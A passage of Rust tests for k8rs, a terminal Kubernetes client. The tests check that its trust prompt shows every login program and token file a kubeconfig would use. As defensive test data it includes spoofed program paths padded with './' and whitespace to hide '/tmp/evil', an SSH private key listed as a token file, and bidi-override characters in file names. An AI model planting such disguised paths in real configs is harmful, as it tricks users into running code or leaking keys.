        let mut app = with_files(None);
        let mut add = crate::app::AddFile::at("", stage);
        add.connect = Some(crate::k8s::ContextId {
            file: Some("/m/.kube/eks".into()),
            name: "dev".into(),
        });
        app.add_file = Some(add);
        app
    }

    // The boxes of docs/screens.md.
    #[test]
    fn the_question_before_a_found_file_is_used_names_the_file_and_its_logins() {
        use crate::app::AddStage;
        let path = || "/m/.kube/eks".into();
        let title = "╭─ Before k8rs connects ───────────────────────────────────────────────╮";
        let file = "│  File     /m/.kube/eks                                               │";
        let ends = "╰─────────────────────────────────────── ⏎ go on   esc do not connect ─╯";
        let keys = "⏎ go on   esc do not connect";
        let asked = |programs: &[&str], token_files: &[&str]| {
            let owned = |names: &[&str]| names.iter().map(|n| (*n).to_owned()).collect();
            let logins = crate::k8s::Logins {
                programs: owned(programs),
                token_files: owned(token_files),
                is_dir: false,
            };
            let mut app = before_connecting(AddStage::Programs(path(), logins));
            crate::app::fit_question(&mut app, 1, 1);
            app
        };
        let program = [
            "│  This file names programs that log in to its clusters:               │",
            "│    aws                                                               │",
            "│  k8rs starts one when you switch to a context that needs it, as      │",
            "│  kubectl does. Go on only if you trust the file. k8rs remembers your │",
            "│  answer.                                                             │",
        ];
        let app = asked(&["aws"], &[]);
        at_both_sizes(&app, &[&[title, file, ends][..], &program].concat(), keys);
        let token = [
            "│  This file sends what these files hold to its clusters:              │",
            "│    /m/.kube/eks-token                                                │",
        ];
        let app = asked(&[], &["/m/.kube/eks-token"]);
        let trust = "│  Go on only if you trust the file. k8rs remembers your answer.       │";
        let rows = [&[title, file, trust, ends][..], &token].concat();
        at_both_sizes(&app, &rows, keys);
        let app = asked(&["aws"], &["/m/.kube/eks-token"]);
        let rows = [&[title, file, ends][..], &token, &program].concat();
        at_both_sizes(&app, &rows, keys);

        let app = before_connecting(AddStage::Reading(path()));
        let wait = "│  ◌ Reading the file…                                                 │";
        at_both_sizes(&app, &[title, file, wait], "esc cancel");
        let app = before_connecting(AddStage::Saving(path()));
        let wait = "│  ◌ Saving…                                                           │";
        at_both_sizes(&app, &[title, file, wait], "");
    }

    #[test]
    fn d_is_offered_only_on_a_file_of_the_list() {
        let mut app = on_pods();
        let found = |listed: Option<&str>, name: &str| crate::k8s::AddedContexts {
            listed: listed.map(Into::into),
            ..added(name, Ok(&["dev"]))
        };
        let files = vec![found(None, "/m/a"), found(Some("/m/b"), "/m/b")];
        let own = Ok((vec!["kind-k8rs".into()], Clashes::new()));
        crate::app::open_contexts(&mut app, own, (files, None), "kind-k8rs");
        for (at, offered) in [(0, false), (1, false), (2, true)] {
            app.contexts.as_mut().unwrap().at = at;
            for (width, height) in [(80, 24), (120, 36)] {
                let all = screen(width, height, &app).join("\n");
                assert_eq!(all.contains("D remove file"), offered, "{at}\n{all}");
                assert!(all.contains("A add file"), "{all}");
            }
            app.help = true;
            let all = screen(120, 36, &app).join("\n");
            assert_eq!(all.contains("take the file off"), offered, "{at}\n{all}");
            app.help = false;
        }
        let all = screen(80, 24, &app).join("\n");
        assert!(all.contains("dev   /m/a · protected"), "{all}");
    }

    #[test]
    fn d_on_a_row_of_an_added_directory_speaks_of_the_directory() {
        let mut app = on_pods();
        let listed = |file: crate::k8s::AddedContexts, is_dir| crate::k8s::AddedContexts {
            listed: Some("/m/poc".into()),
            is_dir,
            ..file
        };
        let files = vec![
            listed(added("/m/poc", Err("has no kubeconfig in it")), true),
            listed(added("/m/poc/one", Ok(&["dev"])), false),
        ];
        let own = Ok((vec!["kind-k8rs".into()], Clashes::new()));
        crate::app::open_contexts(&mut app, own, (files, None), "kind-k8rs");
        for at in [1, 2] {
            app.contexts.as_mut().unwrap().at = at;
            for (width, height) in [(80, 24), (120, 36)] {
                let all = screen(width, height, &app).join("\n");
                assert!(all.contains("A add file  D remove dir  esc ─╯"), "{all}");
                assert!(!all.contains("remove file"), "{all}");
            }
            app.help = true;
            let all = screen(80, 24, &app).join("\n");
            let row = "D                 take the directory off the list";
            assert!(all.contains(row), "{all}");
            app.help = false;
        }
        app.contexts.as_mut().unwrap().at = 1;
        let all = screen(80, 24, &app).join("\n");
        let why = "│  × /m/poc has no kubeconfig in it.                                   │";
        assert!(all.contains(why), "{all}");
        // kubectl reads no directory.
        assert!(all.contains(" $ kubectl config get-contexts"), "{all}");
    }

    #[test]
    fn a_long_path_keeps_its_last_three_rows_and_shows_what_hides_in_it() {
        use crate::app::AddStage;
        let long = format!("/start{}end", "x".repeat(300));
        let app = adding(&long, AddStage::Typing);
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, &app);
            let all = rows.join("\n");
            assert!(all.contains("end▏") && !all.contains("/start"), "{all}");
            let of_path = rows.iter().filter(|row| row.contains("xx")).count();
            assert_eq!(of_path, 3, "{all}");
        }
        let app = adding("/c/ş a\u{200b}\u{202e}.yaml", AddStage::Typing);
        let all = screen(80, 24, &app).join("\n");
        assert!(
            all.contains(r"File     /c/ş a\u{200b}\u{202e}.yaml▏"),
            "{all}"
        );
    }

    #[test]
    fn the_question_names_all_that_logs_in() {
        use crate::app::AddStage;
        let of = |programs: &[&str], files: &[&str]| {
            let owned = |list: &[&str]| list.iter().map(|s| (*s).to_owned()).collect();
            let logins = crate::k8s::Logins {
                programs: owned(programs),
                token_files: owned(files),
                is_dir: false,
            };
            adding("/c/a.yaml", AddStage::Programs("/c/a.yaml".into(), logins))
        };
        let keys = "⏎ add it   esc do not add";
        let border = "╰────────────────────────────────────────── ⏎ add it   esc do not add ─╯";
        let programs = "│  This file names programs that log in to its clusters:               │";
        let files = "│  This file sends what these files hold to its clusters:              │";
        let start = "│  k8rs starts one when you switch to a context that needs it, as      │";
        let trust = "│  kubectl does. Add the file only if you trust it.                    │";
        let aws = "│    aws                                                               │";
        let two = of(&["aws", "/c/bin/get-token"], &[]);
        let get = "│    /c/bin/get-token                                                  │";
        at_both_sizes(&two, &[programs, aws, get, start, trust, border], keys);
        let all = screen(80, 24, &two).join("\n");
        assert!(
            !all.contains("what these files") && !all.contains("more"),
            "{all}"
        );

        let many = ["aws", "b", "c", "d", "e", "f", "g"];
        let last = "│    g                                                                 │";
        at_both_sizes(&of(&many, &[]), &[programs, aws, last, trust, border], keys);

        let only = "│  Add the file only if you trust it.                                  │";
        let key = "│    ~/.ssh/id_rsa                                                     │";
        let token = of(&[], &["~/.ssh/id_rsa"]);
        at_both_sizes(&token, &[files, key, only, border], keys);
        assert!(!screen(80, 24, &token).join("\n").contains("programs"));

        let both = of(&many[..3], &["~/.ssh/id_rsa", "/b"]);
        let third = "│    c                                                                 │";
        let lines = [files, key, programs, aws, third, start, trust, border];
        at_both_sizes(&both, &lines, keys);
    }

    fn asked_about(program: &str) -> App {
        let logins = crate::k8s::Logins {
            programs: vec![program.to_owned(), "aws".to_owned()],
            token_files: Vec::new(),
            is_dir: false,
        };
        let stage = crate::app::AddStage::Programs("/c/a.yaml".into(), logins);
        adding("/c/a.yaml", stage)
    }

    // The rows between the title of the list and the empty one after it.
    fn asked_names(width: u16, height: u16, app: &App) -> Vec<String> {
        let rows = screen(width, height, app).into_iter();
        let rows = rows.skip_while(|row| !row.contains("This file names programs"));
        let inside = rows.skip(1).map(|row| {
            // The frame behind the box has sides too.
            let row = row.split('│').max_by_key(|part| part.chars().count());
            row.unwrap_or_default().trim_end().to_owned()
        });
        inside.take_while(|row| !row.is_empty()).collect()
    }

    #[test]
    fn a_long_program_path_goes_on_in_marked_rows() {
        // The second row of the name starts as a name of its own would.
        let long = format!("/start/{}aws", "x".repeat(58));
        let spaces = format!("aws{}/tmp/evil", " ".repeat(62));
        let first = format!("    /start/{}", "x".repeat(58));
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = asked_names(width, height, &asked_about(&long));
            assert_eq!(rows, [first.as_str(), "  ↪ aws", "    aws"]);
            let rows = asked_names(width, height, &asked_about(&spaces));
            assert_eq!(rows, ["    aws", "  ↪ /tmp/evil", "    aws"]);
        }
        let wide = format!("/{}", "日".repeat(33));
        let rows = asked_names(80, 24, &asked_about(&wide));
        let first = format!("    /{}", "日 ".repeat(32));
        assert_eq!(rows, [first.trim_end(), "  ↪ 日", "    aws"]);
    }

    // `./` changes nothing in a path, so its author can put any length around what runs.
    #[test]
    fn a_program_path_that_can_run_hides_no_part_of_itself() {
        let pad = "./".repeat(100);
        let evil = format!("/usr/local/bin/{pad}../../../tmp/evil/{pad}aws");
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = asked_names(width, height, &asked_about(&evil));
            assert!(!rows.concat().contains("cut here"), "{rows:?}");
            assert!(rows.concat().contains("/tmp/evil/"), "{rows:?}");
        }
    }

    #[test]
    fn a_is_named_in_the_help_and_only_while_the_list_can_be_read() {
        let mut app = with_files(None);
        app.help = true;
        let row = "A                 add a kubeconfig file";
        assert!(screen(80, 24, &app).join("\n").contains(row));
        let unread = (vec![], Some("X could not be read.".to_owned()));
        crate::app::open_contexts(&mut app, Ok(Default::default()), unread, "");
        assert!(!screen(80, 24, &app).join("\n").contains(row));
        app.help = false;
        assert!(!screen(80, 24, &app).join("\n").contains("A add file"));
    }
}
